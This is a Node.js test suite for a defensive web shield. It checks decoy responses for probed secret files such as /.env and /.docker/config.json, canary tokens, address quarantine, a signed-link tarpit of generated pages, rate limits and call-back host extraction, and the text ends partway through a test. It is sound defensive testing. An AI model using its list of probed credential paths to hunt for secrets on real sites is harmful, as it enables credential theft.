// Follow-up pages and the reports that tie addresses together (Node.js). Pure in-process: no sockets are opened.
// Responses are written to a real http.ServerResponse on an in-memory stream, time is a clock the tests set, and the
// rule server is a stubbed fetch that signs its answers with a made-up pairing secret. Every name, word, host and
// address in these tests is made up.
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import { Duplex } from 'node:stream';
import { test } from 'node:test';
import { Shield, callbackHost, POLICY_CAPS } from '../node/redme-shield.mjs';

process.env.REDME_SHIELD_QUIET = '1';
process.env.REDME_SHIELD_SBOM = '0'; // nothing but rule updates and reports is asked of the stubbed rule server
// No test here may reach the network: outside the stubbed rule server every call fails, and is counted.
let strayCalls = 0;
globalThis.fetch = async () => { strayCalls++; throw new TypeError('no network in these tests'); };
const V = JSON.parse(fs.readFileSync(new URL('./maze_vectors.json', import.meta.url), 'utf8'));
const SECRET = 'shs_test_pairing_secret_0123456789';
const IP = V.ip;
const OTHER = V.other_ip;
const CRAWLER = '66.249.66.1';
const HOUR = V.wall - 7200; // when the links of these tests were signed: longer ago than a quarantine lasts

// An engine with the section in force the way a signed policy puts it there, a fixed time and a clock the test moves.
function engine(opts = {}, { section = V.section, mode = 'on', stack = 'node', chain = null } = {}) {
  const s = new Shield({ seed: V.seed, url: V.url, ...opts });
  const t = { wall: V.wall, ms: 1000 };
  s._mzWall = () => t.wall;
  s._mzClock = () => t.ms;
  const r = s._mazeTry(section, { mode, stack, chain });
  return { s, t, r, prefix: r.prefix };
}
const get = (s, path, ip = IP, more = {}) => s.decideRequest({ path, clientIp: ip, host: 'app.example.com', ...more });
const linksIn = (body, prefix) => [...new Set([...body.matchAll(/\/[a-z]+\/[a-z]+\/[0-9a-f]{47}(?:\/[a-z0-9_.-]+)?/g)].map((m) => m[0]).filter((l) => l.startsWith(prefix)))];
const linkIn = (body, prefix) => linksIn(body, prefix)[0] || '';
// Follows links breadth-first from `start`, `n` pages. Returns the pages.
function walk(s, prefix, start, n, t = null, ip = IP) {
  const queue = [start];
  const seen = new Set(queue);
  const pages = [];
  while (queue.length && pages.length < n) {
    if (t) t.ms += 2100;
    const d = get(s, queue.shift(), ip);
    pages.push(d);
    if (!d || d.status !== 200) continue;
    for (const l of linksIn(d.body, prefix)) if (!seen.has(l)) { seen.add(l); queue.push(l); }
  }
  return pages;
}
// The link a decoy carries for `ip` (which is quarantined by asking for the decoy).
function enter(s, prefix, ip = IP, more = {}) {
  const d = get(s, '/.env', ip, more);
  return linkIn(d.body, prefix);
}
const token = (s, layer, cur, { t = HOUR, ip = IP, sid = 'ab12cd34' } = {}) => s._mazeToken(t, s._orig(ip), sid, layer, cur);

// ---- shared vectors -------------------------------------------------------------------------------------------------

test('vectors: path, address mark and every page, byte for byte', () => {
  for (const stack of ['node', 'python', 'go']) {
    for (const stream of [false, true]) {
      const { s, t, prefix } = engine({}, { stack });
      assert.equal(prefix, V.expect.prefix);
      assert.equal(s._orig(IP), V.expect.orig);
      assert.equal(s._orig(OTHER), V.expect.other_orig);
      s._quarantineIp(IP);
      const rows = V.expect.pages.filter((p) => p.stack === stack && p.stream === stream);
      assert.ok(rows.length >= 20);
      for (const p of rows) {
        t.ms += 61_000;
        assert.equal(token(s, p.layer, p.cur), p.token);
        const d = get(s, `${prefix}${p.token}`, IP, { _stream: stream });
        assert.equal(d.status, 200);
        assert.equal(d.contentType, p.ct);
        if (p.drip) {
          assert.deepEqual({ total: d.drip.total, bps: d.drip.bps, ms: d.drip.ms }, { total: p.drip.total, bps: p.drip.bps, ms: p.drip.ms });
          assert.equal(s._mazeDripHead(d.drip, 70).toString('hex'), p.drip.head_hex);
          assert.equal(d.headers['Content-Disposition'], p.disposition);
        } else assert.equal(d.body, p.body, `${stack} ${stream} layer ${p.layer} cursor ${p.cur}`);
      }
      s.close();
    }
  }
});

test('vectors: the line a decoy gets, per kind of decoy', () => {
  for (const [path, body] of Object.entries(V.expect.decoys)) {
    const { s } = engine();
    assert.equal(get(s, path).body, body, path);
    s.close();
  }
  // Decoys that are not line-oriented text get no line.
  assert.ok(!V.expect.decoys['/.git/head'].includes(V.expect.prefix));
  assert.ok(!V.expect.decoys['/.docker/config.json'].includes(V.expect.prefix));
  assert.ok(V.expect.decoys['/.env'].includes(`${V.expect.prefix}`));
});

test('vectors: both canary forms, and what each says when it comes back', () => {
  const plain = new Shield({ seed: V.seed });
  const { s: tied } = engine({}, { chain: V.chain });
  const c = V.expect.canary;
  assert.equal(plain.mintCanary(IP, '/.env'), c.first.decoy);
  assert.equal(plain.mintCanary(IP, 'dlp'), c.first.dlp);
  assert.equal(tied.mintCanary(IP, '/.env'), c.second.decoy);
  assert.equal(tied.mintCanary(IP, 'dlp'), c.second.dlp);
  assert.equal(tied._canaryFor(IP, '2', 'abc'), c.second.maze);
  // Every form is recognised by every engine with the seed, whatever is in force there.
  for (const eng of [plain, tied, new Shield({ seed: V.seed })]) {
    assert.equal(eng._canaryIn(c.first.decoy).length, 12);
    assert.equal(eng._canaryIn(c.first.dlp).slice(12), 'd');
    assert.equal(eng._canaryIn(c.second.decoy), `${V.expect.orig}${c.second.decoy.slice(13, 17)}o`);
    assert.equal(eng._canaryIn(c.second.dlp).slice(12), 'p');
    assert.equal(eng._canaryIn(c.second.maze).slice(12), 'z');
    for (const tok of [c.first.decoy, c.second.decoy, c.second.maze]) assert.equal(eng.verifyCanary(`Bearer ${tok}`), true);
  }
  // One changed character: not a canary.
  assert.equal(plain._canaryIn(`${c.second.decoy.slice(0, -1)}${c.second.decoy.endsWith('0') ? '1' : '0'}`), '');
  assert.equal(new Shield({ seed: `${V.seed}x` }).verifyCanary(c.second.decoy), false);
  for (const eng of [plain, tied]) eng.close();
});

test('vectors: the call-back host of an attack request, and requests that name none', () => {
  for (const [p, q, want] of V.expect.callback) assert.deepEqual(callbackHost(p, q, V.chain.oast), want, `${p}?${q}`);
});

// ---- off means off ---------------------------------------------------------------------------------------------------

test('off by default: not announced, and a decoy is the same bytes as without the feature', () => {
  assert.equal(POLICY_CAPS, 'p2;fleet1;dlp1;maze1;chain1');
  const base = new Shield({ seed: V.seed });
  const want = get(base, '/.env');
  // Switched on locally, no policy: nothing changes.
  const local = new Shield({ seed: V.seed, maze: 'on' });
  assert.deepEqual(get(local, '/.env'), want);
  assert.equal(local.stats().maze.mode, 'off');
  // A section arrives, the local switch is off: nothing changes, and no path is claimed.
  const { s: off, r } = engine({}, { mode: 'off' });
  assert.deepEqual(r, { mode: 'off', prefix: null });
  assert.deepEqual(get(off, '/.env'), want);
  assert.equal(get(off, `${V.expect.prefix}${token(off, 1, 0)}`), off._forbidden, 'a quarantined address gets the ordinary refusal');
  // In force: the decoy carries one more line, and the rest of it is the same bytes.
  const { s: on } = engine();
  const got = get(on, '/.env');
  assert.ok(got.body.startsWith(want.body));
  assert.match(got.body.slice(want.body.length), /^[A-Z]+_[A-Z]+_URL=\/[a-z]+\/[a-z]+\/[0-9a-f]{47}\n$/);
  // Withdrawn: back to the same bytes.
  const { s: gone } = engine();
  gone._maze = null;
  assert.deepEqual(get(gone, '/.env'), want);
  for (const s of [base, local, off, on, gone]) s.close();
});

test('local setting and policy: the lower mode wins, and every limit is the lowest of local, policy and fixed maximum', () => {
  assert.equal(engine({}, { mode: 'observe' }).r.mode, 'observe');
  assert.equal(engine({}, { section: { ...V.section, mode: 'observe' } }).r.mode, 'observe');
  assert.equal(engine({}, { mode: 'bogus' }).r.mode, 'off');
  const lim = (opts, limits) => engine(opts, { section: { ...V.section, limits } }).s.stats().maze.limits;
  // Nothing named: the defaults.
  assert.deepEqual(lim({}, {}), { conc: 8, per_ip_min: 30, global_min: 600, max_bytes: 65536, drip_ms: 20000, drip_bps: 512, session_reqs: 400 });
  // A policy cannot raise what the operator has (here: the defaults).
  assert.deepEqual(lim({}, { conc: 64, per_ip_min: 120, global_min: 6000, max_bytes: 262144, drip_ms: 60000, drip_bps: 2048, session_reqs: 2000 }),
    { conc: 8, per_ip_min: 30, global_min: 600, max_bytes: 65536, drip_ms: 20000, drip_bps: 512, session_reqs: 400 });
  // The operator raises a limit: the policy value counts up to it; the fixed maximum is the end of it.
  assert.equal(lim({ mazeLimits: { conc: 9999 } }, { conc: 9999 }).conc, 64);
  assert.equal(lim({ mazeLimits: { conc: 32 } }, { conc: 64 }).conc, 32);
  assert.equal(lim({ mazeLimits: { per_ip_min: 100 } }, { per_ip_min: 60 }).per_ip_min, 60);
  // A policy lowers.
  assert.equal(lim({}, { conc: 1, max_bytes: 1024 }).conc, 1);
  assert.equal(lim({}, { max_bytes: 1024 }).max_bytes, 1024);
  // Nonsense locally: the default.
  assert.equal(lim({ mazeLimits: { conc: -4, per_ip_min: 'many', global_min: 1.5 } }, {}).conc, 8);
});

test('a central address is used only on the rule server the engine is connected to', () => {
  const { s } = engine();
  assert.deepEqual(s._maze.central, V.section.central.filter((u) => u.startsWith('https://rules.example/')));
  assert.deepEqual(engine({ url: 'https://other.example' }).s._maze.central, [V.section.central[1]]);
  assert.deepEqual(engine({ url: 'https://elsewhere.example' }).s._maze.central, []);
  assert.deepEqual(engine({ url: 'http://rules.example' }).s._maze.central, [], 'never over plain http');
  // Without one, the field is filled like a canary address: nothing of the policy's is put into the page.
  const { s: none, prefix } = engine({ url: 'https://elsewhere.example' });
  none._quarantineIp(IP);
  const c1 = V.expect.pages.find((p) => p.stack === 'node' && p.layer === 3 && p.body.includes('ZZ_HOOK='));
  const page = get(none, `${prefix}${token(none, 3, c1.cur)}`).body;
  assert.match(page, /ZZ_HOOK=[a-z]+:\/\/[a-z]+:[a-z0-9]{4}_[0-9a-f]{32}@[a-z]+\.internal/);
  assert.ok(!page.includes('.example'));
});

// ---- who gets a page ---------------------------------------------------------------------------------------------------

test('the way in: a decoy, its link, a page, the links in it', () => {
  const { s, t, prefix } = engine();
  const link = enter(s, prefix);
  assert.equal(s.stats().quarantine.ips, 1);
  const pages = walk(s, prefix, link, 25, t);
  assert.equal(pages.length, 25, 'the pages go on');
  for (const p of pages) {
    assert.equal(p.status, 200);
    assert.deepEqual(p.headers, { 'Cache-Control': 'private, no-store', 'X-Robots-Tag': 'noindex, nofollow', 'Content-Security-Policy': "default-src 'none'", 'X-Content-Type-Options': 'nosniff' });
  }
  const st = s.stats().maze;
  assert.equal(st.served, 25);
  assert.equal(st.sessions, 1);
  assert.ok(st.bytes > 500);
  // Different decoys and different addresses lead to pages in different formats.
  const formats = new Set();
  for (let i = 0; i < 12; i++) {
    const ip = `45.40.0.${i + 1}`;
    for (const p of walk(s, prefix, linkIn(get(s, '/.env', ip).body, prefix), 6, t, ip)) formats.add(p.contentType);
  }
  assert.ok(formats.size >= 4, [...formats].join(' | '));
  // Anything else this address asks for: the ordinary refusal, as before.
  assert.equal(get(s, '/account'), s._forbidden);
  assert.equal(get(s, `${prefix}`), s._forbidden);
  assert.equal(get(s, `${prefix}index.html`), s._forbidden);
});

test('a link that does not verify leaves no trace: the request goes to the application', () => {
  const { s, prefix } = engine();
  const good = `${prefix}${token(s, 1, 0)}`;
  const bad = [
    `${good.slice(0, -1)}${good.endsWith('0') ? '1' : '0'}`,          // one character of the signature
    `${good.slice(0, prefix.length + 3)}0${good.slice(prefix.length + 4)}`, // one character of what is signed
    `${good}0`, `${good}/`, `${good}/a/b`, `${good}/${'a'.repeat(41)}`, `${good}/a?b`, good.slice(0, -1),
    `${prefix}${'0'.repeat(47)}`, `${prefix}${'z'.repeat(47)}`,
    `${prefix}${token(new Shield({ seed: 'another-seed-0123456789abcdef' }), 1, 0)}`,
  ];
  for (const path of bad) assert.equal(get(s, path, OTHER), null, path);
  const st = s.stats();
  assert.deepEqual([st.maze.served, st.maze.refusedCap, st.maze.observed, st.maze.rotations, st.blocked, st.quarantine.ips], [0, 0, 0, 0, 0, 0]);
  // The same paths through the middleware: the application is called, nothing is added to the response.
  for (const path of bad.slice(0, 3)) {
    const x = exchange(s, { url: path, ip: OTHER });
    assert.equal(x.passed(), true);
    assert.deepEqual(x.res.getHeaderNames(), []);
  }
  // A quarantined address with a bad link gets what it gets everywhere else.
  s._quarantineIp(IP);
  assert.equal(get(s, bad[0]), s._forbidden);
  assert.equal(s.stats().maze.refusedCap, 0);
});

test('a valid link from an address that is not quarantined: no page, nobody quarantined', () => {
  const { s, prefix } = engine();
  const link = `${prefix}${token(s, 1, 0, { ip: OTHER })}`;
  for (let i = 0; i < 5; i++) assert.equal(get(s, link, OTHER), null);
  const st = s.stats();
  assert.equal(st.quarantine.ips, 0);
  assert.equal(st.maze.served, 0);
  assert.equal(st.maze.rotations, 0, 'its own link: not a different address');
  assert.equal(get(s, '/account', OTHER), null);
});

test('another worker with the same seed answers the link while the quarantine it stands for lasts, and quarantines nobody', () => {
  const a = engine();
  const b = engine();
  const link = enter(a.s, a.prefix);
  assert.equal(a.s.stats().quarantine.ips, 1);
  // Worker B never saw the decoy request. The link is this address's own and was signed a moment ago.
  assert.equal(get(b.s, link).status, 200);
  assert.equal(b.s.stats().quarantine.ips, 0, 'nobody is quarantined by following a link');
  assert.equal(get(b.s, '/account'), null, 'and nothing else changes for this address on this worker');
  // From another address the same link is not answered there (and is reported as used elsewhere).
  assert.equal(get(b.s, link, OTHER), null);
  assert.equal(b.s.stats().maze.rotations, 1);
  // When the quarantine has run out (30 minutes by default), so has this.
  b.t.wall = V.wall + 1799;
  assert.equal(get(b.s, link).status, 200);
  b.t.wall = V.wall + 1800;
  assert.equal(get(b.s, link), null);
  // A shorter quarantine: a shorter time. With escalating quarantine the first one lasts two minutes.
  const short = engine({ quarantineTtlMs: 60_000 });
  short.t.wall = V.wall + 59;
  assert.equal(get(short.s, link).status, 200);
  short.t.wall = V.wall + 60;
  assert.equal(get(short.s, link), null);
  const esc = engine({ quarantineEscalate: true });
  esc.t.wall = V.wall + 119;
  assert.equal(get(esc.s, link).status, 200);
  esc.t.wall = V.wall + 120;
  assert.equal(get(esc.s, link), null);
  // An engine with another seed does not know the link at all.
  const { s: foreign } = engine({ seed: 'another-seed-0123456789abcdef' });
  assert.equal(get(foreign, link), null);
});

test('a worker that holds no quarantine answers a link only when signature, address and age all fit; one alone is not enough', () => {
  const b = engine();
  const fresh = (over = {}) => `${b.prefix}${token(b.s, 1, 0, { t: V.wall, ...over })}`;
  const none = () => assert.deepEqual([b.s.stats().maze.served, b.s.stats().quarantine.ips, b.s.stats().blocked], [0, 0, 0]);
  // Signed here for this address a moment ago, but one character of the signature differs.
  const good = fresh();
  assert.equal(get(b.s, `${good.slice(0, -1)}${good.endsWith('0') ? '1' : '0'}`), null);
  // Signed by an engine with another seed, for this address, a moment ago.
  assert.equal(get(b.s, `${b.prefix}${token(new Shield({ seed: 'another-seed-0123456789abcdef' }), 1, 0, { t: V.wall })}`), null);
  // A valid signature and a moment ago, but signed for another address.
  assert.equal(get(b.s, fresh({ ip: OTHER })), null);
  // A valid signature for this address, but older than a quarantine lasts (the link itself is good for a day).
  assert.equal(get(b.s, fresh({ t: V.wall - 1800 })), null);
  none();
  // All three fit: a page. The links in it carry the time of the first one, so following them renews nothing.
  const page = get(b.s, good);
  assert.equal(page.status, 200);
  const inner = linksIn(page.body, b.prefix).filter((l) => l !== good);
  assert.ok(inner.length > 0);
  b.t.ms += 2100;
  assert.equal(get(b.s, inner[0]).status, 200);
  b.t.wall = V.wall + 1800;
  for (const l of inner) assert.equal(get(b.s, l), null);
  assert.equal(b.s.stats().quarantine.ips, 0);
  assert.equal(get(b.s, '/account'), null);
});

test('a decoy carries the link only for an address that is quarantined at that moment', () => {
  const { s, prefix } = engine();
  // 64 addresses of one /24 are quarantined; the 65th gets the decoy, is not quarantined, and gets no link.
  for (let i = 1; i <= 64; i++) assert.ok(get(s, '/.env', `45.50.0.${i}`).body.includes(prefix), `address ${i}`);
  const d = get(s, '/.env', '45.50.0.65');
  assert.equal(d.status, 200);
  assert.ok(!d.body.includes(prefix));
  assert.equal(s.stats().quarantine.ips, 64);
});

test('a client in a /56 that is quarantined whole gets the link in its decoy and a page, like one in a /64', () => {
  const { s, prefix } = engine();
  const at = (j, host = 1) => `2001:db8:7:${(0x200 + j).toString(16)}::${host}`;
  for (let j = 0; j < 8; j++) assert.ok(get(s, '/.env', at(j)).body.includes(prefix), `/64 number ${j + 1}`);
  // The ninth /64 makes the /56 quarantined, and its decoy carries the link all the same.
  const ninth = get(s, '/.env', at(8));
  assert.equal(s.stats().quarantineWide[56], 1);
  assert.ok(ninth.body.includes(prefix));
  // An address the table has never seen, in that /56, with a link of its own that is older than a quarantine lasts.
  const old = (ip) => `${prefix}${token(s, 1, 0, { ip })}`;
  assert.equal(get(s, old(at(0x50)), at(0x50)).status, 200, 'held by the /56');
  // Control: the same kind of link from an address in another /56 gets nothing; once that address is quarantined by itself it does.
  assert.equal(get(s, old('2001:db8:7:300::1'), '2001:db8:7:300::1'), null);
  assert.ok(get(s, '/.env', '2001:db8:7:300::1').body.includes(prefix));
  assert.equal(get(s, old('2001:db8:7:300::1'), '2001:db8:7:300::1').status, 200);
});

test('known crawlers, the allow-list, isProtected, private addresses and the QA token never get a page', () => {
  const page = (s, prefix, ip, more) => get(s, `${prefix}${token(s, 1, 0, { ip })}`, ip, more);
  // A known crawler, even if it were in the quarantine table.
  {
    const { s, prefix } = engine();
    assert.ok(s.crawlerOf(CRAWLER));
    assert.equal(s._quarantineIp(CRAWLER), false, 'a crawler is not quarantined in the first place');
    s._quarantine.set(CRAWLER, performance.now() + 600_000);
    assert.equal(page(s, prefix, CRAWLER), null);
    assert.equal(s.stats().crawlers.byRule.maze, 1);
    assert.equal(s.stats().maze.served, 0);
  }
  // The allow-list.
  {
    const { s, prefix } = engine({ allowIps: [IP] });
    s._quarantine.set(IP, performance.now() + 600_000);
    assert.equal(page(s, prefix, IP), null);
    assert.equal(s.stats().allowlisted, 2, 'counted where the page would have been, and where the refusal would have been');
  }
  // isProtected.
  {
    const { s, prefix } = engine({ isProtected: (req) => req.user === 'paying' });
    s._quarantineIp(IP);
    assert.equal(page(s, prefix, IP, { req: { user: 'paying' } }), null);
    assert.equal(s.stats().protectedHits, 2);
    assert.equal(page(s, prefix, IP, { req: { user: '' } }).status, 200);
  }
  // Private and loopback addresses.
  for (const ip of ['10.1.2.3', '127.0.0.1', '192.168.1.9', '::1', 'fd00::1', '']) {
    const { s, prefix } = engine();
    s._quarantine.set(ip, performance.now() + 600_000);
    assert.equal(page(s, prefix, ip), null, ip);
    assert.equal(s.stats().maze.served, 0);
  }
  // The QA token: the decoy it gets has no link, and a link is not answered.
  {
    const { s, prefix } = engine({ testToken: 'qa-token-0123456789abcdef' });
    const qa = { headers: { 'x-redme-shield-test': 'qa-token-0123456789abcdef' } };
    assert.ok(!get(s, '/.env', IP, qa).body.includes(prefix));
    s._quarantineIp(IP);
    assert.equal(page(s, prefix, IP, qa), s._forbidden, 'the QA request sees the quarantine, not a page');
    assert.equal(s.stats().maze.served, 0);
  }
});

test('a quarantine narrowed to one forwarded client or one User-Agent: no link, no page', () => {
  // An undeclared proxy: the quarantine names the proxy address together with the forwarded client.
  {
    const { s, prefix } = engine();
    const d = get(s, '/.env', IP, { clientScope: '198.51.100.9' });
    assert.ok(!d.body.includes(prefix), 'no link in the decoy');
    assert.equal(s.stats().quarantine.scoped, 1);
    const link = `${prefix}${token(s, 1, 0)}`;
    assert.equal(get(s, link, IP, { clientScope: '198.51.100.9' }), s._forbidden);
    assert.equal(get(s, link, IP, { clientScope: '198.51.100.10' }), null, 'another client behind the same address is not touched');
    // Even with the bare address quarantined as well, a request that carries a forwarded client is not answered.
    s._quarantineIp(IP);
    assert.equal(get(s, link, IP, { clientScope: '198.51.100.10' }), s._forbidden);
    assert.equal(s.stats().maze.served, 0);
  }
  // quarantineScope: 'ip+ua' switches the feature off as a whole.
  {
    const h = ruleServer({ maze: 'on', quarantineScope: 'ip+ua' });
    h.restore();
    assert.equal(h.s.stats().maze.enabled, false);
    assert.ok(!h.s._caps.includes('maze1'));
  }
});

test('observe: counted, not answered (local setting, policy, engine mode, decoy mode)', () => {
  const cases = [
    [{}, { mode: 'observe' }],
    [{}, { section: { ...V.section, mode: 'observe' } }],
    [{ mode: 'observe' }, {}],
    [{ mirageMode: 'observe' }, {}],
  ];
  for (const [opts, how] of cases) {
    const { s, prefix } = engine(opts, how);
    s._quarantineIp(IP);
    const d = get(s, `${prefix}${token(s, 1, 0)}`);
    assert.ok(d === null || d === s._forbidden, 'never a page');
    assert.equal(d, opts.mode === 'observe' ? null : s._forbidden);
    assert.deepEqual([s.stats().maze.observed, s.stats().maze.served], [1, 0], JSON.stringify([opts, how.mode]));
  }
  // The decoy carries the link in observe as well: otherwise there would be nothing to count.
  const { s, prefix } = engine({}, { mode: 'observe' });
  assert.ok(get(s, '/.env').body.includes(prefix));
});

test('an expired link, a link from the future, and a method other than GET or HEAD', () => {
  const { s, t, prefix } = engine();
  s._quarantineIp(IP);
  const link = `${prefix}${token(s, 1, 0)}`;
  assert.equal(get(s, link).status, 200);
  assert.equal(get(s, link, IP, { method: 'HEAD' }).status, 200);
  for (const method of ['POST', 'PUT', 'DELETE', 'OPTIONS']) assert.equal(get(s, link, IP, { method }), s._forbidden, method);
  t.wall = HOUR + 86_400;
  assert.equal(get(s, link).status, 200, 'the last second');
  t.wall = HOUR + 86_401;
  assert.equal(get(s, link), s._forbidden, 'after 24 hours');
  t.wall = HOUR - 301;
  assert.equal(get(s, link), s._forbidden, 'issued in the future');
  t.wall = HOUR - 300;
  assert.equal(get(s, link).status, 200, 'five minutes of clock difference between workers');
});

test('a link used from another address is reported, and answered only if that address is quarantined too', () => {
  const h = ruleServer({ maze: 'on' });
  const { s } = h;
  s._mzWall = () => V.wall;
  s._mazeTry(V.section, {});
  const prefix = s._maze.prefix;
  const link = `${prefix}${token(s, 1, 0)}`;
  assert.equal(get(s, link, OTHER), null, 'not quarantined: no page');
  assert.equal(s.stats().quarantine.ips, 0, 'and following the link quarantines nobody');
  assert.equal(s.stats().maze.rotations, 1);
  s._quarantineIp(OTHER);
  assert.equal(get(s, link, OTHER).status, 200);
  assert.equal(s.stats().maze.rotations, 2);
  const local = h.events_.filter((e) => e.type === 'maze_rotate');
  assert.equal(local.length, 1, 'told once per address in ten seconds');
  assert.equal(local[0].ip, OTHER);
  h.restore();
});

// ---- limits ------------------------------------------------------------------------------------------------------------

test('limits: per address, per process, per second and per link; over one, the ordinary refusal', () => {
  // Per address and minute.
  {
    const { s, t, prefix } = engine({}, { section: { ...V.section, limits: { per_ip_min: 3 } } });
    s._quarantineIp(IP);
    s._quarantineIp(OTHER);
    const link = `${prefix}${token(s, 1, 0)}`;
    for (let i = 0; i < 3; i++) { t.ms += 1100; assert.equal(get(s, link).status, 200); }
    t.ms += 1100;
    assert.equal(get(s, link), s._forbidden, 'the fourth in a minute');
    assert.equal(get(s, `${prefix}${token(s, 1, 0, { ip: OTHER })}`, OTHER).status, 200, 'another address has its own count');
    assert.equal(s.stats().maze.refusedCap, 1);
    t.ms += 60_000;
    assert.equal(get(s, link).status, 200, 'a minute later');
  }
  // Per process and minute.
  {
    const { s, t, prefix } = engine({}, { section: { ...V.section, limits: { global_min: 5 } } });
    const ips = Array.from({ length: 8 }, (_, i) => `45.20.0.${i + 1}`);
    let ok = 0;
    for (const ip of ips) { s._quarantineIp(ip); t.ms += 1100; if (get(s, `${prefix}${token(s, 1, 0, { ip })}`, ip) !== s._forbidden) ok++; }
    assert.equal(ok, 5);
    assert.equal(s.stats().maze.refusedCap, 3);
  }
  // Per process and second: a hundredth of nothing — with the default minute limit of 600 it is 100.
  {
    const { s, t, prefix } = engine({ mazeLimits: { per_ip_min: 120, global_min: 6000 } }, { section: { ...V.section, limits: { per_ip_min: 120, global_min: 6000 } } });
    let ok = 0;
    for (let i = 0; i < 300; i++) { const ip = `45.21.${i >> 6}.${(i & 63) + 1}`; s._quarantineIp(ip); if (get(s, `${prefix}${token(s, 1, 0, { ip })}`, ip) !== s._forbidden) ok++; }
    assert.equal(ok, 100, 'no more than 100 pages start in one second, whatever the minute limit is');
    t.ms += 1000;
    s._quarantineIp(IP);
    assert.equal(get(s, `${prefix}${token(s, 1, 0)}`).status, 200);
  }
  // Per link (all pages reached from one decoy).
  {
    const { s, t, prefix } = engine({}, { section: { ...V.section, limits: { session_reqs: 4 } } });
    s._quarantineIp(IP);
    for (let i = 0; i < 4; i++) { t.ms += 61_000; assert.equal(get(s, `${prefix}${token(s, 2, i)}`).status, 200); }
    t.ms += 61_000;
    assert.equal(get(s, `${prefix}${token(s, 2, 5)}`), s._forbidden);
    assert.equal(get(s, `${prefix}${token(s, 2, 5, { sid: '00000001' })}`).status, 200, 'another decoy link has its own count');
  }
  // The size of one answer.
  {
    const { s, prefix } = engine({}, { stack: 'go', section: { ...V.section, limits: { max_bytes: 1024 } } });
    s._quarantineIp(IP);
    const cur = V.expect.pages.find((p) => p.stack === 'go' && !p.stream && p.layer === 2 && p.body.startsWith('{"items":[{"k"')).cur;
    const page = get(s, `${prefix}${token(s, 2, cur)}`);
    assert.ok(page.body.length <= 1024 && page.body.length > 300);
    assert.doesNotThrow(() => JSON.parse(page.body), 'a list is ended early, not cut in the middle');
    const whole = V.expect.pages.find((p) => p.stack === 'go' && !p.stream && p.layer === 2 && p.cur === cur).body;
    assert.ok(JSON.parse(whole).items.length === 64 && JSON.parse(page.body).items.length < 64);
  }
});

test('what is counted per address and per link is bounded', () => {
  const { s, t, prefix } = engine({ mazeLimits: { global_min: 6000 } }, { section: { ...V.section, limits: { global_min: 6000 } } });
  for (let i = 0; i < 5000; i++) {
    const ip = `45.${30 + (i >> 14)}.${(i >> 6) & 255}.${(i & 63) + 1}`;
    s._quarantine.set(ip, performance.now() + 600_000);
    if (i % 90 === 0) t.ms += 1000;
    get(s, `${prefix}${token(s, 1, 0, { ip, sid: i.toString(16).padStart(8, '0') })}`, ip);
  }
  assert.ok(s._mz.perIp.size <= 4096);
  assert.ok(s._mz.sess.size <= 4096);
  assert.equal(s.stats().maze.sessions, 4096);
});

// ---- the response ----------------------------------------------------------------------------------------------------

// A response the way Node's HTTP server builds it, on an in-memory stream instead of a socket.
function exchange(shield, { url = '/', method = 'GET', headers = {}, ip = IP, hold = false } = {}) {
  const wire = [];
  const held = [];
  const socket = new Duplex({ read() {}, write(chunk, enc, cb) { wire.push(Buffer.from(chunk)); if (hold) held.push(cb); else cb(); }, highWaterMark: hold ? 1 : undefined });
  socket.remoteAddress = ip;
  const req = new http.IncomingMessage(socket);
  req.method = method; req.url = url; req.httpVersionMajor = 1; req.httpVersionMinor = 1;
  req.headers = { host: 'app.example.com', ...headers };
  const res = new http.ServerResponse(req);
  res.assignSocket(socket);
  let passed = false;
  shield.expressMiddleware()(req, res, () => { passed = true; });
  const read = () => {
    const raw = Buffer.concat(wire);
    const cut = raw.indexOf('\r\n\r\n');
    const head = raw.subarray(0, cut).toString('latin1');
    let body = raw.subarray(cut + 4);
    const hs = {};
    for (const line of head.split('\r\n').slice(1)) { const i = line.indexOf(':'); hs[line.slice(0, i).toLowerCase()] = line.slice(i + 1).trim(); }
    let complete = true;
    if (/chunked/i.test(hs['transfer-encoding'] || '')) {
      const out = [];
      complete = false;
      for (let at = 0; at < body.length;) {
        const eol = body.indexOf('\r\n', at);
        const n = parseInt(body.subarray(at, eol).toString('latin1'), 16);
        if (!n) { complete = true; break; }
        out.push(body.subarray(eol + 2, eol + 2 + n));
        at = eol + 2 + n + 2;
      }
      body = Buffer.concat(out);
    }
    return { status: Number(head.slice(9, 12)), headers: hs, body: body.toString(), bytes: body, complete };
  };
  return { req, res, socket, wire, held, passed: () => passed, read };
}
const tick = () => new Promise((r) => setImmediate(r));
// Timers on made-up time while `fn` runs: `tick(ms)` moves the clock and runs what is due, `live()` counts the timers
// that exist. (The engine's timers do not keep the process alive, so the runtime does not list them.)
async function madeUpTimers(fn) {
  const realSet = globalThis.setTimeout;
  const realClear = globalThis.clearTimeout;
  let now = 0;
  let seq = 0;
  const timers = new Map();
  globalThis.setTimeout = (cb, ms = 0, ...a) => { const h = { id: ++seq, at: now + ms, run: () => cb(...a), unref() { return h; }, ref() { return h; }, hasRef() { return false; } }; timers.set(h.id, h); return h; };
  globalThis.clearTimeout = (h) => { if (h && typeof h === 'object' && timers.has(h.id)) timers.delete(h.id); else realClear(h); };
  const tick = (ms) => {
    const end = now + ms;
    for (;;) {
      let next = null;
      for (const h of timers.values()) if (h.at <= end && (!next || h.at < next.at || (h.at === next.at && h.id < next.id))) next = h;
      if (!next) break;
      timers.delete(next.id);
      now = next.at;
      next.run();
    }
    now = end;
  };
  try { await fn({ tick, live: () => timers.size }); } finally { globalThis.setTimeout = realSet; globalThis.clearTimeout = realClear; }
}

// Counts the timers that exist while `fn` runs (the engine's timers do not keep the process alive, so the runtime
// does not list them).
async function countingTimers(fn) {
  const realSet = globalThis.setTimeout;
  const realClear = globalThis.clearTimeout;
  const live = new Set();
  globalThis.setTimeout = (cb, ms, ...a) => { const h = realSet(() => { live.delete(h); cb(...a); }, ms); live.add(h); return h; };
  globalThis.clearTimeout = (h) => { live.delete(h); return realClear(h); };
  try { await fn(() => live.size); } finally { globalThis.setTimeout = realSet; globalThis.clearTimeout = realClear; }
}

test('middleware: a page is written without calling the application, with headers that keep it out of caches and indexes', () => {
  const { s, prefix } = engine();
  s._quarantineIp(IP);
  const html = V.expect.pages.find((p) => p.stack === 'node' && p.stream && p.ct.startsWith('text/html'));
  const x = exchange(s, { url: `${prefix}${html.token}` });
  assert.equal(x.passed(), false, 'the application is not called');
  const r = x.read();
  assert.equal(r.status, 200);
  assert.equal(r.body, html.body);
  assert.equal(r.headers['cache-control'], 'private, no-store');
  assert.equal(r.headers['x-robots-tag'], 'noindex, nofollow');
